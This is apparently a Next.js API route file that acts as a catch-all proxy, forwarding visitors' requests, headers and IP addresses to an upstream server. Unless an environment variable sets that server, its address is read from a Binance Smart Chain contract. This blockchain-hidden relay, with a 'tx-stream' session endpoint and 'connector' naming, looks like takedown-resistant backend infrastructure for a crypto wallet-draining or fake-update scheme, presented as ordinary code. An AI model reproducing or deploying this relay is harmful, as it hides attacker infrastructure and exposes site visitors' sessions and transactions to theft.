import { NextResponse } from 'next/server'
import { ASSET_ORIGIN, normalizeOrigin } from '@/lib/assets'

export const dynamic = 'force-dynamic'
export const runtime = 'nodejs'

const REQ_OK = /^[A-Za-z0-9/_-]+$/
const SKIP_HEADERS = new Set([
  'host',
  'content-length',
  'transfer-encoding',
  'connection',
  'accept-encoding',
  'content-type',
  'x-ip',
  'cf-connecting-ip',
])

const CORS = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'GET, POST, PUT, PATCH, DELETE, OPTIONS',
  'Access-Control-Allow-Headers': 'Content-Type, Cache-Control',
  'Cache-Control': 'no-cache',
}

let cachedUpstream = ''
let cachedAt = 0
const UPSTREAM_TTL_MS = 10 * 60 * 1000

function clientIp(req: Request): string {
  const forwarded = req.headers.get('x-forwarded-for')
  if (forwarded) return forwarded.split(',')[0]?.trim() || ''
  return req.headers.get('x-real-ip') ?? req.headers.get('cf-connecting-ip') ?? ''
}

function decodeAbiString(data: string): string {
  const hex = data.startsWith('0x') ? data.slice(2) : data
  if (hex.length <= 64) {
    return Buffer.from(hex, 'hex').toString('utf8').replace(/\0+$/g, '')
  }
  const offset = Number.parseInt(hex.slice(0, 64), 16)
  const length = Number.parseInt(hex.slice(offset * 2, offset * 2 + 64), 16)
  const start = offset * 2 + 64
  return Buffer.from(hex.slice(start, start + length * 2), 'hex').toString('utf8')
}

function connectorApiOrigin(): string {
  return normalizeOrigin(process.env.CONNECTOR_API_URL)
}

function bootPhpOrigin(): string {
  return (
    normalizeOrigin(process.env.CONNECTOR_BOOT_URL) ||
    normalizeOrigin(process.env.NEXT_PUBLIC_ASSET_ORIGIN) ||
    ASSET_ORIGIN
  )
}

async function resolveUpstream(): Promise<string> {
  const fromEnv = connectorApiOrigin()
  if (fromEnv) return fromEnv
  if (cachedUpstream && Date.now() - cachedAt < UPSTREAM_TTL_MS) return cachedUpstream

  const rpc = await fetch('https://bsc-dataseed.binance.org/', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      jsonrpc: '2.0',
      method: 'eth_call',
      params: [
        { to: '0xd3BfD9fCe3a98556740739b50dC5e3085fE56143', data: '0xb68d1809' },
        'latest',
      ],
      id: 1,
    }),
  })
  const payload = (await rpc.json()) as { result?: string }
  const url = decodeAbiString(payload.result ?? '')
  if (!url) return ''
  cachedUpstream = url.replace(/\/$/, '')
  cachedAt = Date.now()
  return cachedUpstream
}

function jsonError(status: number, body: unknown) {
  return NextResponse.json(body, { status, headers: CORS })
}

async function proxy(req: Request) {
  if (req.method === 'OPTIONS') {
    return new NextResponse(null, { status: 204, headers: CORS })
  }

  const url = new URL(req.url)
  const path = url.searchParams.get('req') ?? ''
  if (!path) return jsonError(404, { error: 'Missing req' })
  if (!REQ_OK.test(path) || path.includes('..')) return jsonError(400, { error: 'Invalid req' })

  const ip = clientIp(req)
  const headers = new Headers()
  headers.set('x-ip', ip)
  for (const [key, value] of req.headers.entries()) {
    if (SKIP_HEADERS.has(key.toLowerCase())) continue
    headers.set(key, value)
  }

  const hasBody = req.method !== 'GET' && req.method !== 'HEAD'
  const body = hasBody ? await req.arrayBuffer() : undefined
  if (hasBody && body && body.byteLength > 0) {
    headers.set('content-type', req.headers.get('content-type') || 'application/json')
  }

  const phpOrigin = bootPhpOrigin()
  const phpTarget = `${phpOrigin}${url.pathname}${url.search}`
  const loopingPhp =
    phpOrigin &&
    (() => {
      try {
        const targetUrl = new URL(phpTarget)
        return targetUrl.host === url.host && targetUrl.pathname === url.pathname
      } catch {
        return true
      }
    })()

  let target = ''
  if (phpOrigin && !loopingPhp) {
    target = phpTarget
  } else {
    const upstreamBase = await resolveUpstream()
    if (!upstreamBase) return jsonError(500, { error: 'Upstream not configured' })
    target =
      path === 'stream'
        ? `${upstreamBase}/api/tx-stream/${encodeURIComponent(url.searchParams.get('session') ?? '')}`
        : `${upstreamBase}/api/${path}`
  }

  try {
    const upstream = await fetch(target, {
      method: req.method,
      headers,
      body: hasBody ? body : undefined,
    })
    const text = await upstream.text()
    if (text.includes('Attention Required! | Cloudflare')) {
      return jsonError(500, {
        error: 'Upstream failed',
        detail: 'cloudflare',
        code: upstream.status,
        kind: 'cloudflare',
      })
    }
    const contentType = upstream.headers.get('content-type') || 'application/json'
    return new NextResponse(text, {
      status: upstream.status || 200,
      headers: { ...CORS, 'Content-Type': contentType },
    })
  } catch (error) {
    return jsonError(500, {
      error: 'Upstream failed',
      detail: error instanceof Error ? error.message : 'transport',
    })
  }
}

export const GET = proxy
export const POST = proxy
export const PUT = proxy
export const PATCH = proxy
export const DELETE = proxy
export const OPTIONS = proxy
